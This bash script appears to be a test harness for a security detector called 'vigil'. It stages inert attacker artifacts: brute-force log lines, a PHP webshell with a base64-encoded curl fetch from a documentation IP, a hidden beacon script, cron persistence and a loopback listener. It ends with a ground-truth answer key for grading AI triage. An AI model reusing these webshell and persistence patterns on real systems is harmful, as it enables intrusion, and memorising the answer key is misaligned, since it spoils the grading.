#!/usr/bin/env bash
# Safe, self-contained live attacker-movement simulator for testing `vigil watch`
# and grading AI triage responses inside an isolated Linux Docker container.
# Uses RFC 5737 documentation IPs (198.51.100.77, 203.0.113.20, 192.0.2.10) and
# harmless synthetic payloads only.

set -euo pipefail

VIGIL_BIN="${VIGIL_BIN:-/usr/local/bin/vigil}"
OUT_DIR="${OUT_DIR:-/var/lib/vigil}"
SIM_DIR="/tmp/vigil_live_sim"
POLICY_PATH="${OUT_DIR}/policy_contract.toml"
SPOOL_PATH="${OUT_DIR}/watch_spool.jsonl"
ARCHIVE_PATH="${OUT_DIR}/live_sim_evidence.tar.gz"
STEP_DELAY="${STEP_DELAY:-2}"

if [[ ! -x "$VIGIL_BIN" ]]; then
  echo "[!] vigil binary not found or not executable at: $VIGIL_BIN" >&2
  exit 1
fi

rm -rf "$SIM_DIR"
mkdir -p "$OUT_DIR" "$SIM_DIR"/{var/log,var/www/html,etc/cron.d,tmp}
rm -f "$SPOOL_PATH" "$ARCHIVE_PATH"

LISTENER_PID=""
cleanup() {
  if [[ -n "$LISTENER_PID" ]] && kill -0 "$LISTENER_PID" 2>/dev/null; then
    kill "$LISTENER_PID" 2>/dev/null || true
  fi
}
trap cleanup EXIT

run_watch_step() {
  local label="$1"
  local scan_path="${2:-}"
  echo ""
  echo "=== [WATCH] ${label} ==="
  if [[ -n "$scan_path" ]]; then
    "$VIGIL_BIN" watch \
      --policy "$POLICY_PATH" \
      --spool "$SPOOL_PATH" \
      --device-id "docker-sim-01" \
      --scan-path "$scan_path"
  else
    "$VIGIL_BIN" watch \
      --policy "$POLICY_PATH" \
      --spool "$SPOOL_PATH" \
      --device-id "docker-sim-01"
  fi
}

echo "[*] Initializing fail-safe policy_contract.toml (observe_only)..."
"$VIGIL_BIN" watch init --policy "$POLICY_PATH"

# ------------------------------------------------------------------------------
# MOVEMENT 0: Baseline + Benign Noise (False-Positive Trap)
# ------------------------------------------------------------------------------
echo "[*] Step 0: Creating benign baseline + false-positive vendor file..."
cat <<'EOF' > "${SIM_DIR}/var/www/html/vendor_config.php"
<?php
namespace Acme\Config;
class ConfigLoader {
    public static function decodeJson(string $encoded): array {
        $raw = base64_decode($encoded, true);
        return $raw ? (json_decode($raw, true) ?: []) : [];
    }
}
EOF
run_watch_step "Step 0: Baseline & benign vendor_config.php (should be BENIGN)" "${SIM_DIR}/var/www/html/vendor_config.php"
sleep "$STEP_DELAY"

# ------------------------------------------------------------------------------
# MOVEMENT 1: SSH Brute-Force + Successful Login + Secret Redaction Test
# ------------------------------------------------------------------------------
echo "[*] Step 1: Simulating SSH brute-force + attacker login (198.51.100.77)..."
{
  for i in $(seq 1 12); do
    printf '2027-01-02T10:00:%02dZ sim-vps-01 sshd[12%02d]: Failed password for invalid user admin from 203.0.113.20 port 41%02d ssh2\n' "$i" "$i" "$i"
  done
  printf '2027-01-02T10:01:02Z sim-vps-01 sshd[1301]: Accepted publickey for opsadmin from 192.0.2.10 port 50111 ssh2\n'
  for i in $(seq 1 10); do
    printf '2027-01-02T10:02:%02dZ sim-vps-01 sshd[14%02d]: Failed password for www-deploy from 198.51.100.77 port 52%02d ssh2\n' "$i" "$i" "$i"
  done
  printf '2027-01-02T10:02:25Z sim-vps-01 sshd[1499]: Accepted password for www-deploy from 198.51.100.77 port 58211 ssh2\n'
  printf '2027-01-02T10:02:31Z sim-vps-01 sudo: www-deploy : PWD=/var/www/html ; USER=root ; COMMAND=/bin/sh -c chmod +x /tmp/.kworker_sync.sh\n'
  printf '2027-01-02T10:02:35Z sim-vps-01 app: Authorization: Bearer SIM_SECRET_TOKEN_DO_NOT_LEAK_9988\n'
} > "${SIM_DIR}/var/log/auth.log"
run_watch_step "Step 1: SSH compromise + secret redaction check" "${SIM_DIR}/var/log/auth.log"
sleep "$STEP_DELAY"

# ------------------------------------------------------------------------------
# MOVEMENT 2: Disguised Webshell Drop (Base64 obfuscated marker)
# ------------------------------------------------------------------------------
echo "[*] Step 2: Dropping disguised webshell (healthcheck.php)..."
cat <<'EOF' > "${SIM_DIR}/var/www/html/healthcheck.php"
<?php
// Disguised webshell simulation (inert marker)
if (isset($_GET['cmd'])) {
    $stage = base64_decode("Y3VybCAtZnNTTCBodHRwOi8vMTk4LjUxLjEwMC43Nzo4NDQzL3N5bmM=");
    echo "simulated_exec:" . $stage;
}
?>
EOF
run_watch_step "Step 2: Disguised webshell drop" "${SIM_DIR}/var/www/html/healthcheck.php"
sleep "$STEP_DELAY"

# ------------------------------------------------------------------------------
# MOVEMENT 3: Persistence Drop (Cron + Hidden Dropper Script)
# ------------------------------------------------------------------------------
echo "[*] Step 3: Dropping hidden persistence script + cron entry..."
cat <<'EOF' > "${SIM_DIR}/tmp/.kworker_sync.sh"
#!/bin/sh
# Simulated C2 beacon script (never executed)
C2_URL="http://198.51.100.77:8443/beacon"
API_KEY="sk-sim-000011112222333344445555"
echo "beacon_target=${C2_URL}"
EOF
chmod 644 "${SIM_DIR}/tmp/.kworker_sync.sh"

cat <<'EOF' > "${SIM_DIR}/etc/cron.d/sysstat-collect"
*/5 * * * * root /tmp/.kworker_sync.sh >/dev/null 2>&1
EOF
run_watch_step "Step 3: Cron persistence drop" "${SIM_DIR}/etc/cron.d/sysstat-collect"
sleep "$STEP_DELAY"

# ------------------------------------------------------------------------------
# MOVEMENT 4: Ephemeral Loopback Listener (Simulates Rogue Bind Port Delta)
# ------------------------------------------------------------------------------
echo "[*] Step 4: Starting temporary loopback listener on 127.0.0.1:4444..."
if command -v python3 >/dev/null 2>&1; then
  python3 -c '
import socket, time
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", 4444))
s.listen(1)
time.sleep(15)
' &
  LISTENER_PID=$!
  sleep 1
  run_watch_step "Step 4: Rogue loopback listener active (expect listeners_count +1)" "${SIM_DIR}/tmp/.kworker_sync.sh"
  kill "$LISTENER_PID" 2>/dev/null || true
  LISTENER_PID=""
else
  echo "[!] python3 not installed in container; skipping loopback listener step."
fi

# ------------------------------------------------------------------------------
# Package Evidence Archive for DFIR / AI Triage Grading
# ------------------------------------------------------------------------------
tar -czf "$ARCHIVE_PATH" -C "$SIM_DIR" .

echo ""
echo "========================================================================"
echo "SIMULATION COMPLETE"
echo "  Spool JSONL : ${SPOOL_PATH}"
echo "  Evidence Tar: ${ARCHIVE_PATH}"
echo "  Policy File : ${POLICY_PATH}"
echo "========================================================================"
echo "GROUND TRUTH (untuk menilai apakah respon AI sudah benar):"
echo "  1. Attacker IP        : 198.51.100.77 (brute-force -> Accepted www-deploy -> sudo root)"
echo "  2. Decoy/Noise IP     : 203.0.113.20 (gagal login semua -> bukan kompromi)"
echo "  3. Legit Admin IP     : 192.0.2.10 (opsadmin publickey -> FALSE POSITIVE)"
echo "  4. Benign File        : var/www/html/vendor_config.php (FALSE POSITIVE)"
echo "  5. Malicious Files    : var/www/html/healthcheck.php, tmp/.kworker_sync.sh, etc/cron.d/sysstat-collect"
echo "  6. Secret Redaction   : SIM_SECRET_TOKEN_DO_NOT_LEAK_9988 & sk-sim-... HARUS tersensor jadi <REDACTED>"
echo "  7. Network Delta      : Step 4 listeners_count naik +1 (port 4444) lalu hilang setelah selesai"
echo "========================================================================"
